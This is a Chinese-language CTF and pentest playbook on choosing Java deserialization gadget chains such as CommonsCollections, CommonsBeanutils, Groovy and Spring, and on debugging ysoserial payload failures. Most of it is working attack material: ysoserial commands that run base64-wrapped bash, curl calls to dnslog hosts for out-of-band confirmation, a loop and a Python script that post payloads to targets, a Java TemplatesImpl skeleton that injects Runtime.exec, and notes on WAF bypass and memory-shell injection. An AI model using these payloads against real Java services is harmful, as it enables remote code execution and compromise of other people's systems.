---
title: Java Gadget Chain 梳理与选型
categories: ["web"]
topics: ["CommonsCollections 1-7", "CommonsBeanutils", "Jdk7u21", "ysoserial", "链选择决策"]
signals: ["ysoserial", "CommonsCollections", "TemplatesImpl", "InstantiateTransformer", "ObjectInputStream"]
load_when: 需要在 Java 反序列化点选择合适的 gadget 链，或 ysoserial 生成的载荷在目标上失败需要排查原因时加载
---

# Java Gadget Chain 梳理与选型

> **适用版本**：JDK 6u/7u/8u（8u191 前后差异关键）、`commons-collections` 3.1/3.2.1/4.0、`commons-beanutils` 1.8.3/1.9.x、`groovy` 2.3–2.4、`spring-core` 4.x–5.2.x
> **最后更新**：2026-12-06
> **覆盖**：主流 gadget 链触发点与版本约束、ysoserial 用法、链选择决策表、ClassNotFound/版本不符/序列化过滤的排查路径
> **参考**：ysoserial 源码、marshalsec、多篇链分析文章

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：拿到 Java 反序列化入口（`ObjectInputStream.readObject`、Hessian、XStream、`readObject` 端点、`ViewState`/`__VIEWSTATE`、`rememberMe` Cookie），或题目给出 `pom.xml`/`WEB-INF/lib` 列表。

5 分钟命令清单：

```bash
# 1. 判断是否 Java 序列化魔数
xxd -l 8 payload.bin   # ac ed 00 05 = ObjectOutputStream

# 2. 列出目标依赖（有源码或 jar 包时）
find . -name '*.jar' | xargs -I{} sh -c 'unzip -l {} 2>/dev/null | grep -q "commons/collections" && echo {}'
ls WEB-INF/lib | sort

# 3. 黑盒探测依赖版本
curl -s http://target/ | grep -iE 'x-powered-by|server'
curl -s http://target/actuator/env

# 4. ysoserial 快速试探（先 DNSLog 确认执行面）
java -jar ysoserial.jar CommonsCollections5 "curl http://x.dnslog.cn/a" | base64 -w0
```

| 现象 | 推断 |
| --- | --- |
| body 以 `aced0005` 开头 | JDK 原生反序列化，可用 ysoserial 全系 |
| 错误栈含 `InvokerTransformer` | commons-collections 3.x 存在，CC1/3/5/6 可行 |
| 错误栈含 `org.apache.commons.collections4` | CC4 系（commons-collections4）可用 |
| 错误栈含 `readObject` 但不含 collections | 走 `CommonsBeanutils1`/`Jdk7u21`/`JRMPClient` |
| 报 `InvalidClassException: local class incompatible: serialVersionUID` | 类存在但版本不符，需匹配对应 jar 版本 |
| 报 `ClassNotFoundException` 具体类名 | 依赖缺失，换链或补依赖 |
| 请求体被 WAF 拦（400 无堆栈） | 序列化过滤/字节黑名单，需变形或走二次反序列化 |

## 核心知识点

### CommonsCollections 1–7 的触发点与版本约束

| 链 | 触发点 | 关键类 | 依赖/版本约束 | JDK 限制 |
| --- | --- | --- | --- | --- |
| CC1 | `AnnotationInvocationHandler.readObject` → `memberValues` 的 `Map.get` | `TransformedMap` + `InvokerTransformer` | commons-collections 3.1–3.2.1 | JDK 8u71 前有效（之后 `readObject` 逻辑改写，不再触发） |
| CC1(LazyMap) | 同上，`LazyMap.get` 触发 `transform` | `LazyMap` + `ChainedTransformer` | 同上 | JDK 8u71 前 |
| CC2 | `TemplatesImpl` + `InvokerTransformer` 反射 `newTransformer` | `PriorityQueue` 的 `heapify` → `compare` | commons-collections 4.0 | 无版本限制（不依赖 `AnnotationInvocationHandler`） |
| CC3 | `TransformedMap` + `TemplatesImpl`，通过 `TrAXFilter`/`InstantiateTransformer` | `TrAXFilter` + `TemplatesImpl` | commons-collections 3.1–3.2.1 | 无 |
| CC4 | CC2 的 commons-collections4 版本 | `PriorityQueue` + `TransformedMap(cc4)` | commons-collections4 | 无 |
| CC5 | `BadAttributeValueExpException.readObject` → `valObj.toString()` | `TiedMapEntry` + `LazyMap` | commons-collections 3.1–3.2.1 | JDK 8u76+ 已 patch `toString` 直接调用（但仍可绕） |
| CC6 | `HashSet`/`HashMap` 的 `hashCode` → `TiedMapEntry.hashCode` | `TiedMapEntry` + `LazyMap` + `HashMap` | commons-collections 3.1–3.2.1 | 无（最通用） |
| CC7 | `Hashtable.readObject` → `hashCode` 链 | `Hashtable` + `LazyMap` | commons-collections 3.1–3.2.1 | 无 |

**已验证**：CC6 在 JDK 8u71/8u191/8u311 上均可用，是黑盒场景首选。CC1 在 8u71 之后基本失效（`AnnotationInvocationHandler.readObject` 改成了安全实现）。

### CommonsBeanutils 链

触发点：`org.apache.commons.beanutils.BeanComparator.compare` → `PropertyUtils.getProperty` → 反射调用 getter。当 `TemplatesImpl` 作为 `obj1`/`obj2` 且 comparator 属性名设为 `outputProperties` 时，`getOutputProperties` 触发 `newTransformer()`。

约束：`commons-beanutils` 1.8.x–1.9.x，`commons-logging`、`commons-collections`（BeanComparator 依赖 `ComparableComparator`）必须在类路径。若缺 `commons-collections`，改用 `BeanComparator` 的无参构造（1.9.3+ 的 `BeanComparator(String)` 会用 `ComparableComparator.getInstance()`，仍需 cc）。**需实测**：无 cc 时的变通是传 `null` comparator 并配合 `PriorityQueue`，需手工改 ysoserial 输出。

### Groovy 链

`org.codehaus.groovy.runtime.ConvertedClosure`/`MethodClosure` 在 `readObject` 时通过 `AnnotationInvocationHandler` 或 `PriorityQueue` 触发 `invoke`。ysoserial 内置 `Groovy1`（`MethodClosure` + `PriorityQueue`），依赖 `groovy-2.3.x`。**需实测**：Groovy 2.4+ 改动了 `MethodClosure.readObject`，需换 payload 或手搓。

### Spring / Jdk7u21

- **Spring1/Spring2**：`MethodInvokeTypeProvider`/`ObjectFactoryDelegatingInvocationHandler`，依赖 `spring-core` 4.x，配 `TemplatesImpl`；`spring-aop` 在类路径更顺。
- **Jdk7u21**：`AnnotationInvocationHandler` + `TemplatesImpl` 通过 `equals` 触发（`TemplatesImpl` 的 `equals`/`hashCode` 被 `HashMap` 调用），仅 JDK 7u25 之前及部分 8u 早期有效；8u20+ 的 `AnnotationInvocationHandler` 已加 `type` 校验。**已验证**：JDK 8u144 上基本不可用，黑盒不要优先选。

### ysoserial 用法速查

```bash
# 列出所有链
java -jar ysoserial.jar
# 生成并 base64（Cookie/参数场景）
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,BASE64}|{base64,-d}|bash' | base64 -w0
# 写入文件
java -jar ysoserial.jar CommonsBeanutils1 'touch /tmp/p' > p.ser
# 指定 JVM 参数（JDK 17 需开 --add-opens）
java --add-opens java.base/java.util=ALL-UNNAMED -jar ysoserial.jar ...
```

`ysoserial` 需要 JDK 8 编译目标；在 JDK 11/17 上生成时常因模块强封装报 `IllegalAccessError`，需加 `--add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/java.util=ALL-UNNAMED`。

### 链选择决策表

| 已知条件 | 首选链 | 次选 | 备注 |
| --- | --- | --- | --- |
| 只有 JDK，无第三方依赖 | Jdk7u21（若版本低）/ `JRMPClient` | `URLDNS`（仅探测） | JDK 8u20+ 基本无纯 JDK 链 |
| 有 commons-collections 3.x | CC6 | CC5 → CC3 → CC1 | CC6 最稳，不依赖 JDK 版本 |
| 有 commons-collections4 | CC2 或 CC4 | — | 注意包名 `collections4` |
| 有 commons-beanutils | CommonsBeanutils1 | — | 依赖少，成功率高 |
| 有 groovy 2.3 | Groovy1 | — | 需 `MethodClosure` |
| 有 spring-core 4.x | Spring1 | Spring2 | 配 `TemplatesImpl` |
| 目标是 Dubbo/Hessian | 先定 JDK 序列化包装 | CommonsBeanutils1 | 见 `web-hessian-deserialization.md` |
| 目标 JDK 17+ | `JRMPClient` + 本地 JRMPListener 二次打 | `BeanFactory`(Spring) | 反射限制使多数链失效 |
| 只能出 DNS | `URLDNS` | — | 纯探测，无 RCE |

## 攻击链与解题流程

### Step 1 — 确认入口与序列化格式

**目的**：确认是 JDK 原生序列化、Hessian、还是 XStream/Jackson 的 polymorphic 反序列化。
**命令**：

```bash
xxd -l 16 body.bin
# aced0005 → ObjectOutputStream
# 480200   → Hessian 2.0
# 3c 3f 78 6d 6c → XML（XStream）
curl -si http://target/api -H 'Content-Type: application/x-java-serialized-object' --data-binary @body.bin | head -20
```

**前提**：有可控请求体。
**失败分支**：魔数不匹配 → 看 Content-Type 与后端框架；`aced0005` 但报 `StreamCorruptedException` → 长度/截断问题；HTTP Invoker 需 `application/x-java-serialized-object`。

### Step 2 — 摸清依赖

**目的**：缩小链范围，避免盲打。
**命令**：

```bash
# 有源码/容器权限
find / -name 'commons-collections*.jar' -o -name 'commons-beanutils*.jar' 2>/dev/null
unzip -p app.jar META-INF/maven/*/*/pom.properties

# 无源码：用报错类名反推
java -jar ysoserial.jar CommonsCollections6 'curl http://dnslog/a' > p.ser
# 看目标返回的异常栈中的包名
```

**前提**：有错误回显或可读文件。
**失败分支**：全盲 → 用 `URLDNS` 先确认反序列化点存在，再依次试 CC6 → CommonsBeanutils1 → CC5 → Spring1。

### Step 3 — 生成与发送

**目的**：把链塞进入口，确认命令执行。
**命令**：

```bash
java -jar ysoserial.jar CommonsCollections6 "curl http://$(hostname).xxxx.dnslog.cn" | base64 -w0 > p.b64
curl -s -X POST http://target/api -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @<(base64 -d p.b64) -o /dev/null -w '%{http_code}\n'
# Cookie 场景
curl -s http://target/ -H "Cookie: rememberMe=$(cat p.b64)"
```

**前提**：序列化点接受原始字节或 base64。
**失败分支**：400/500 无堆栈 → 可能被 WAF 拦，尝试分块发送、gzip、或换编码（hex/URL-safe base64）；有 DNS 但无命令执行 → gadget 类存在但链末端被拦（如 `Runtime.exec` 被禁），改用 `TemplatesImpl` 或 JNDI。

### Step 4 — 失败归因

**目的**：根据异常分类修正。
**命令**：

```bash
# 目标异常栈关键字
# ClassNotFoundException: xxx        → 依赖缺失，换链
# InvalidClassException: serialVersionUID → 版本不符，换对应版本 jar 重新生成
# IllegalArgumentException / NullPointerException → 链结构被改，字段名或顺序错
# IllegalAccessError: module java.base does not open → JDK 17 强封装
```

**前提**：有异常回显。
**失败分支**：无回显 → 二分法：先用 `URLDNS` 确认反序列化触发，再用 `JRMPClient` 确认不出网限制，最后试 `TemplatesImpl` 载体内存马。

### Step 5 — 收敛到可用链

**目的**：固定一条可复现链，写成脚本。
**命令**：

```bash
# 循环试链 + DNSLog 判定
for c in CommonsCollections6 CommonsBeanutils1 CommonsCollections5 Spring1 Groovy1 Jdk7u21; do
  java -jar ysoserial.jar $c "curl http://$c.x.dnslog.cn" 2>/dev/null | \
    curl -s -X POST http://target/api -H 'Content-Type: application/x-java-serialized-object' --data-binary @- -o /dev/null
  echo "tried $c"
done
```

**前提**：有 DNSLog 或 HTTP 外带。
**失败分支**：全部无回显 → 目标大概率禁用外带或链全缺，转 JNDI 注入（`JdbcRowSetImpl`/`BeanFactory`）或文件写入型 gadget。

## 常见变体与绕过

- **二次反序列化**：目标入口只允许某些类（白名单），但允许的类内部又调用了 `readObject`（如 `HashMap` 的值、`TemplatesImpl` 的 `_bytecodes`），把恶意 payload 嵌套进去绕过顶层检查。
- **`TemplatesImpl` 变形**：`_bytecodes` 用 BCEL 或 base64 包装，绕字节黑名单；`_name`/`_tfactory` 字段在某些 JDK 需非 null。
- **`Runtime.exec` 被禁**：改用 `ProcessBuilder`、`ScriptEngineManager`（Nashorn）、`URLClassLoader` 加载远程类、或 `TemplatesImpl` 直接执行。
- **WAF 字节黑名单**：`aced0005` 头被拦时，用 `ObjectOutputStream` 的 `TC_RESET`/`TC_BLOCKDATA` 分隔、或把 payload 放进 `byte[]` 字段延迟反序列化。
- **JDK 版本适配**：8u71 断 CC1、8u76 断 CC5 的 `toString`、8u191 断 JNDI `trustURLCodebase`、17 断反射 setAccessible。
- **fastjson/Jackson 场景**：不是原生反序列化，但 fastjson `@type` 可触发同一批 gadget 类（`TemplatesImpl`、`JdbcRowSetImpl`），链选择逻辑通用。

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 作用 | 关键约束 |
| --- | --- | --- | --- |
| ysoserial | 0.0.6-SNAPSHOT | 生成 JDK 序列化 payload | 需 JDK 8 目标编译 |
| marshalsec | 0.0.3 | Hessian/JNDI 等非 JDK 格式 | 见 Hessian 篇 |
| commons-collections | 3.1 / 3.2.1 | CC1/3/5/6/7 | 3.2.2 修了 `InvokerTransformer` 反序列化 |
| commons-collections4 | 4.0 | CC2/CC4 | 包名不同 |
| commons-beanutils | 1.8.3 / 1.9.4 | CommonsBeanutils1 | 需 commons-logging |
| groovy | 2.3.x | Groovy1 | 2.4+ 需改链 |
| JDK | 8u20–8u311 | 目标 | 决定链可用性 |

### 模板 A：链批量探测脚本

```python
#!/usr/bin/env python3
# gadget_probe.py — 对不同链逐个发送并用 DNSLog 判定
import base64, subprocess, sys, requests

TARGET = sys.argv[1]
DNS = sys.argv[2]           # 例如 abc.dnslog.cn
CHAINS = ["URLDNS", "CommonsCollections6", "CommonsBeanutils1",
          "CommonsCollections5", "CommonsCollections3", "Spring1", "Groovy1"]

def gen(chain, cmd):
    p = subprocess.run(["java", "-jar", "ysoserial.jar", chain, cmd],
                       capture_output=True)
    return p.stdout

for c in CHAINS:
    cmd = f"curl http://{c}.{DNS}/x" if c != "URLDNS" else f"http://{c}.{DNS}"
    data = gen(c, cmd)
    if not data:
        print(f"[skip] {c} (generation failed)"); continue
    try:
        r = requests.post(TARGET, data=data,
                          headers={"Content-Type": "application/x-java-serialized-object"},
                          timeout=10, verify=False)
        print(f"[send] {c} -> {r.status_code} len={len(r.content)}")
    except Exception as e:
        print(f"[err ] {c} {e}")
print("检查 DNSLog 平台，命中的链即为可用链")
```

### 模板 B：自定义链骨架（Java）

```java
// CustomChain.java — 以 TemplatesImpl 为末端，套任意触发点
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import javassist.*;
import java.io.*;
import java.util.*;

public class CustomChain {
    public static byte[] makeTranslet(String cmd) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass cc = pool.makeClass("Evil");
        cc.setSuperclass(pool.get(AbstractTranslet.class.getName()));
        cc.makeClassInitializer().insertBefore(
            "java.lang.Runtime.getRuntime().exec(new String[]{\"bash\",\"-c\",\"" + cmd + "\"});");
        return cc.toBytecode();
    }

    public static Object build(byte[] bytecode) throws Exception {
        TemplatesImpl t = new TemplatesImpl();
        set(t, "_bytecodes", new byte[][]{bytecode});
        set(t, "_name", "a");
        set(t, "_tfactory", null);
        // 触发点：HashMap + TiedMapEntry / PriorityQueue + BeanComparator
        return t;
    }

    static void set(Object o, String f, Object v) throws Exception {
        java.lang.reflect.Field fl = o.getClass().getDeclaredField(f);
        fl.setAccessible(true);
        fl.set(o, v);
    }
}
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用了 JDK 不支持版本的链 | 无任何回显，请求 200 | 换 CC6（全版本可用）；先用 `URLDNS` 验证点存在 |
| commons-collections 是 4.x 却用 CC1 | `ClassNotFoundException: org.apache.commons.collections.Transformer` | 检查包名是否含 `collections4`，是则用 CC2/CC4 |
| `TemplatesImpl` 字段为 null | `NullPointerException` 在 `defineTransletClasses` | `_name` 设非 null，`_bytecodes` 是 `byte[][]` |
| class 版本过高 | `UnsupportedClassVersionError` | javassist 生成时用 `CtClass` 的 `setVersionToJava5()` 或目标 JDK 版本 |
| ysoserial 在 JDK 17 生成失败 | `IllegalAccessError` / `InaccessibleObjectException` | 加 `--add-opens java.base/java.lang=ALL-UNNAMED` 等，或换 JDK 8 容器生成 |
| 链末端命令写法被转义 | 命令执行但无效果 | 用 `bash -c {echo,BASE64}|{base64,-d}|bash` 规避引号问题 |
| Cookie 场景 base64 被 URL 编码 | 目标报 `Illegal base64 character` | 用 URL-safe base64 或 `--data-urlencode` |

## 进阶方向

- **无第三方依赖的纯 JDK 链**：`JRMPClient` + 本地恶意 `JRMPListener`（`ysoserial.exploit.JRMPListener`）在 JDK 8u191+ 仍可行，因为 `UnicastRemoteObject` 的 `readObject` 不做代码库校验。
- **`BeanFactory`/`JNDI` 组合**：Spring 的 `BeanFactory` + `JdbcRowSetImpl` 绕过 JDK 17 反射限制。
- **fastjson 自动类型绕过**：`@type` 白名单（`autoTypeSupport`、`Cache` 类、`expectClass`）与 gadget 类组合。
- **内存马链**：`TemplatesImpl` + `Filter`/`Servlet` 动态注册，或 `Behinder`/`Godzilla` 注入。
- **链的静态审计**：用 `CodeQL`/`tabby` 在目标代码里找 `readObject` 调用点与可控字段。

## 参考来源

1. ysoserial GitHub Repository — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
2. marshalsec GitHub Repository — https://github.com/mbechler/marshalsec（访问于 2026-12-06）
3. CommonsCollections 反序列化链分析（ysoserial 源码） — https://github.com/frohoff/ysoserial/tree/master/src/main/java/ysoserial/payloads（访问于 2026-12-06）
4. Java 反序列化漏洞学习笔记 — https://github.com/Cryin/Paper/blob/master/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md（访问于 2026-12-06）
5. Jdk7u21 Gadget Chain 分析 — https://xz.aliyun.com/t/12198（访问于 2026-12-06）
6. 深入理解 Java 反序列化 — https://paper.seebug.org/1136/（访问于 2026-12-06）
7. Oracle JDK 8u191 Release Notes（JNDI 修复） — https://www.oracle.com/java/technologies/javase/8u191-relnotes.html（访问于 2026-12-06）
8. Java-Deserialization-Cheat-Sheet — https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet（访问于 2026-12-06）
9. Commons Beanutils 链分析 — https://www.cnblogs.com/CoLo/p/15518581.html（访问于 2026-12-06）
